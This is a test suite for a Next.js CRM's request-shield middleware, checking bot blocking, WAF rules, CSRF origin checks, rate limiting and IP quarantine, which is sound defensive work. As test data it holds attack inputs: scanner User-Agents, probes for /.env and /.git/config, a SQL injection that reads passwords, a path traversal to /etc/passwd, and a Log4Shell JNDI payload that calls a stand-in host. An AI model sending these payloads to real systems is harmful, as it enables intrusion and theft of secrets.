import { NextRequest } from 'next/server';
import { beforeEach, describe, expect, it } from 'vitest';
import robots from '@/app/robots';
import { GET as getPublicCardapio } from '@/app/api/public/cardapio/route';
import { __resetRateLimitForTests } from '@/lib/rate-limit';
import {
  __resetRequestShieldForTests,
  evaluateRequestShield,
  extractTrustedClientIp,
} from './request-shield';

describe('RequestShield — Anti-Bot, WAF, CSRF, Rate-Limit & IP Quarantine', () => {
  beforeEach(() => {
    __resetRateLimitForTests();
    __resetRequestShieldForTests();
  });

  it('prioritizes trusted Vercel/Cloudflare IP headers over spoofable x-forwarded-for', () => {
    const req = new NextRequest('https://wacrm.test/api/orders', {
      headers: {
        'x-forwarded-for': '1.1.1.1, 203.0.113.50',
        'x-vercel-forwarded-for': '198.51.100.77',
      },
    });
    expect(extractTrustedClientIp(req)).toBe('198.51.100.77');
  });

  it('blocks offensive hacker scanner User-Agents while allowing Meta, Mercado Pago, Vercel Cron and normal browsers', () => {
    const blockedScanners = [
      'sqlmap/1.8.2#stable (https://sqlmap.org)',
      'Mozilla/5.0 (compatible; Nikto/2.1.6)',
      'Nuclei - Open-source project (github.com/projectdiscovery/nuclei)',
      'masscan/1.3',
      'zgrab/0.x',
      'gobuster/3.6',
    ];

    for (const [idx, ua] of blockedScanners.entries()) {
      const res = evaluateRequestShield(
        new NextRequest('https://wacrm.test/login', {
          headers: {
            'user-agent': ua,
            'x-vercel-forwarded-for': `203.0.113.${10 + idx}`,
          },
        })
      );
      expect(res?.status).toBe(403);
    }

    const legitimateCallers = [
      {
        url: 'https://wacrm.test/api/whatsapp/webhook',
        ua: 'facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)',
      },
      {
        url: 'https://wacrm.test/api/public/meta-catalog.csv',
        ua: 'meta-externalagent/1.1',
      },
      {
        url: 'https://wacrm.test/api/payments/mercado-pago/webhook',
        ua: 'MercadoPago WebHook v1.0',
      },
      {
        url: 'https://wacrm.test/api/cron/ifood-reviews',
        ua: 'vercel-cron/1.0',
      },
      {
        url: 'https://wacrm.test/api/v1/finance/purchases',
        ua: 'python-httpx/0.27.0',
      },
      {
        url: 'https://wacrm.test/dashboard',
        ua: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36',
      },
    ];

    for (const caller of legitimateCallers) {
      const res = evaluateRequestShield(
        new NextRequest(caller.url, {
          headers: {
            'user-agent': caller.ua,
            'x-vercel-forwarded-for': '198.51.100.200',
          },
        })
      );
      expect(res).toBeNull();
    }
  });

  it('blocks secret-stealing and CMS exploit paths (/.env, /.git, /wp-admin, /phpmyadmin, *.php) and quarantines repeat-offender IPs after 3 strikes', () => {
    const attackerIp = '203.0.113.99';
    const exploitUrls = [
      'https://wacrm.test/.env.local',
      'https://wacrm.test/.git/config',
      'https://wacrm.test/wp-login.php',
    ];

    for (const url of exploitUrls) {
      const res = evaluateRequestShield(
        new NextRequest(url, {
          headers: { 'x-vercel-forwarded-for': attackerIp },
        })
      );
      expect(res?.status).toBe(403);
    }

    // 4ª requisição do mesmo IP (mesmo para uma página normal como /login) deve cair na quarentena automática!
    const quarantined = evaluateRequestShield(
      new NextRequest('https://wacrm.test/login', {
        headers: { 'x-vercel-forwarded-for': attackerIp },
      })
    );
    expect(quarantined?.status).toBe(403);
    expect(quarantined?.headers.get('x-security-block')).toBe('ip-quarantined');
  });

  it('blocks path traversal, Log4Shell and SQLi query attacks without affecting legitimate query strings', () => {
    const attacks = [
      'https://wacrm.test/api/public/cardapio?account_id=1%27%20UNION%20SELECT%20password%20FROM%20users--',
      'https://wacrm.test/login?next=..%2F..%2Fetc%2Fpasswd',
      'https://wacrm.test/login?q=%24%7Bjndi%3Aldap%3A%2F%2Fevil.test%2Fa%7D',
    ];

    for (const [idx, url] of attacks.entries()) {
      const res = evaluateRequestShield(
        new NextRequest(url, {
          headers: { 'x-vercel-forwarded-for': `198.51.100.${30 + idx}` },
        })
      );
      expect(res?.status).toBe(403);
    }

    const legit = evaluateRequestShield(
      new NextRequest(
        'https://wacrm.test/api/public/cardapio?account_id=00000000-0000-0000-0000-000000000001',
        { headers: { 'x-vercel-forwarded-for': '198.51.100.88' } }
      )
    );
    expect(legit).toBeNull();
  });

  it('blocks dangerous/WebDAV HTTP methods (405) and oversized Content-Length payloads (413)', () => {
    const webdavRes = evaluateRequestShield(
      new NextRequest('https://wacrm.test/api/orders', {
        method: 'PROPFIND',
        headers: { 'x-vercel-forwarded-for': '198.51.100.41' },
      })
    );
    expect(webdavRes?.status).toBe(405);

    const hugeJsonRes = evaluateRequestShield(
      new NextRequest('https://wacrm.test/api/orders', {
        method: 'POST',
        headers: {
          'x-vercel-forwarded-for': '198.51.100.42',
          origin: 'https://wacrm.test',
          'content-length': String(5 * 1024 * 1024), // 5 MB > 1 MB JSON limit
        },
      })
    );
    expect(hugeJsonRes?.status).toBe(413);
  });

  it('enforces CSRF Origin / Sec-Fetch-Site checks on cookie-authenticated mutations while exempting webhooks and /api/v1/*', () => {
    // Cross-origin POST to cookie-authenticated route -> BLOCKED (403)
    const csrfAttack = evaluateRequestShield(
      new NextRequest('https://wacrm.test/api/finance/entries', {
        method: 'POST',
        headers: {
          host: 'wacrm.test',
          origin: 'https://evil-phishing.example',
          'sec-fetch-site': 'cross-site',
          'x-vercel-forwarded-for': '198.51.100.55',
        },
      })
    );
    expect(csrfAttack?.status).toBe(403);
    expect(csrfAttack?.headers.get('x-security-block')).toBe('csrf-origin');

    // Same-origin POST -> ALLOWED
    const sameOrigin = evaluateRequestShield(
      new NextRequest('https://wacrm.test/api/finance/entries', {
        method: 'POST',
        headers: {
          host: 'wacrm.test',
          origin: 'https://wacrm.test',
          'sec-fetch-site': 'same-origin',
          'x-vercel-forwarded-for': '198.51.100.56',
        },
      })
    );
    expect(sameOrigin).toBeNull();

    // Cross-origin POST to Meta Webhook & API v1 -> ALLOWED
    const metaWebhook = evaluateRequestShield(
      new NextRequest('https://wacrm.test/api/whatsapp/webhook', {
        method: 'POST',
        headers: {
          host: 'wacrm.test',
          origin: 'https://graph.facebook.com',
          'x-vercel-forwarded-for': '198.51.100.57',
        },
      })
    );
    expect(metaWebhook).toBeNull();

    const apiV1 = evaluateRequestShield(
      new NextRequest('https://wacrm.test/api/v1/messages', {
        method: 'POST',
        headers: {
          host: 'wacrm.test',
          origin: 'https://external-hermes.example',
          authorization: 'Bearer wacrm_live_dummy',
          'x-vercel-forwarded-for': '198.51.100.58',
        },
      })
    );
    expect(apiV1).toBeNull();
  });

  it('throttles rapid bot bursts on auth/public endpoints with 429 Retry-After', () => {
    const botIp = '203.0.113.210';
    let lastRes = null;
    for (let i = 0; i < 25; i++) {
      lastRes = evaluateRequestShield(
        new NextRequest('https://wacrm.test/login', {
          method: 'POST',
          headers: {
            host: 'wacrm.test',
            origin: 'https://wacrm.test',
            'x-vercel-forwarded-for': botIp,
          },
        })
      );
      if (lastRes) break;
    }
    expect(lastRes?.status).toBe(429);
    expect(lastRes?.headers.get('retry-after')).toBeTruthy();
  });

  it('validates account_id UUID format on /api/public/cardapio and protects private paths in robots.txt while allowing /api/public/', async () => {
    const badUuidRes = await getPublicCardapio(
      new NextRequest(
        'https://wacrm.test/api/public/cardapio?account_id=not-a-valid-uuid',
        { headers: { 'x-vercel-forwarded-for': '198.51.100.222' } }
      )
    );
    expect(badUuidRes.status).toBe(400);

    const robotsConfig = robots();
    const firstRule = Array.isArray(robotsConfig.rules)
      ? robotsConfig.rules[0]
      : robotsConfig.rules;
    expect(firstRule?.allow).toContain('/api/public/');
    expect(firstRule?.disallow).toContain('/api/');
    expect(firstRule?.disallow).toContain('/financeiro');
  });
});
